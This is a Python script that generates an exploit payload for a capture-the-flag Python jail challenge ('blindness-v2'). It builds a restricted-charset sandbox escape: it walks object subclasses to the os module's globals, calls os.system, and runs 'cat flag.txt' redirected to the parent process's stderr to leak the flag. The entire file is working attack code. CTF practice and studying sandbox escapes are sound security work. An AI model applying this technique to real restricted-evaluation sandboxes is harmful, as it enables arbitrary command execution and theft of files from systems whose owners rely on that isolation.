#!/usr/bin/env python3
"""Generate blindness-v2 exploit payload."""
import json, pathlib

# Sources must match Python 3.14.6 challenge image docstrings
HERE = pathlib.Path(__file__).resolve().parent

SOURCES_EXPR = {
    "tuple_name": "().__class__.__name__",
    "object_name": "().__class__.__base__.__name__",
    "str_name": "flag.__class__.__name__",
    "type_name": "flag.__class__.__class__.__name__",
    "bool_name": "flag.__eq__(flag).__class__.__name__",
    "int_name": "flag.__eq__(flag).__class__.__base__.__name__",
    "tuple_doc": "().__doc__",
    "object_doc": "().__class__.__base__.__doc__",
    "str_doc": "flag.__class__.__doc__",
    "int_doc": "flag.__eq__(flag).__class__.__base__.__doc__",
    "bool_doc": "flag.__eq__(flag).__class__.__doc__",
    "type_doc": "flag.__class__.__class__.__doc__",
}

def load_resolved():
    p = HERE / "py314_sources.json"
    if p.exists():
        return json.loads(p.read_text())
    # fallback: use local interpreter (may mismatch remote)
    flag = "jail{x}"
    return {k: eval(v, {"__builtins__": {}}, {"flag": flag}) for k, v in SOURCES_EXPR.items()}

RESOLVED = load_resolved()

def num_expr(n: int) -> str:
    if n == 0:
        return "flag.__ne__(flag)"
    if n == 1:
        return "flag.__eq__(flag)"
    one = "flag.__eq__(flag)"
    bits = bin(n)[2:]
    e = one
    for bit in bits[1:]:
        e = f"{e}.__lshift__({one})"
        if bit == "1":
            e = f"{e}.__add__({one})"
    return e

def c_fmt() -> str:
    # 'c' from 'object'[4]
    return f"{SOURCES_EXPR['object_name']}.__getitem__({num_expr(4)})"

def char_expr(ch: str) -> str:
    via_ord = f"({num_expr(ord(ch))}).__format__({c_fmt()})"
    best = None
    for name, val in RESOLVED.items():
        if val and ch in val:
            idx = val.find(ch)
            expr = f"{SOURCES_EXPR[name]}.__getitem__({num_expr(idx)})"
            if best is None or len(expr) < len(best):
                best = expr
    return best if best and len(best) <= len(via_ord) else via_ord

def str_expr(s: str) -> str:
    parts = [char_expr(c) for c in s]
    e = parts[0]
    for p in parts[1:]:
        e = f"{e}.__add__({p})"
    return e

def build_payload() -> str:
    os_str = str_expr("os")
    wrap = (
        f"(x for x in ().__class__.__base__.__subclasses__() "
        f"if x.__module__.__eq__({os_str})).__next__()"
    )
    globs = f"{wrap}.__init__.__globals__"
    system_fn = f"{globs}.__getitem__({str_expr('system')})"
    sep = f"{globs}.__getitem__({str_expr('sep')})"
    getppid = f"{globs}.__getitem__({str_expr('getppid')})"
    d_fmt = char_expr("d")

    # Exfil: cat flag.txt > /proc/<parent_pid>/fd/2  (parent stderr -> client)
    cmd_expr = (
        f"{str_expr('cat flag.txt>')}"
        f".__add__({sep})"
        f".__add__({str_expr('proc')})"
        f".__add__({sep})"
        f".__add__({getppid}().__format__({d_fmt}))"
        f".__add__({sep})"
        f".__add__({str_expr('fd')})"
        f".__add__({sep})"
        f".__add__({str_expr('2')})"
    )
    payload = f"{system_fn}({cmd_expr})"
    allowed = set("()._abcdefghijklmnopqrstuvwxyz \n\t\r")
    bad = set(payload) - allowed
    if bad:
        raise SystemExit(f"charset violation: {bad}")
    return payload

if __name__ == "__main__":
    p = build_payload()
    out = HERE / "payload.txt"
    out.write_text(p)
    print(f"wrote {out} ({len(p)} bytes)")
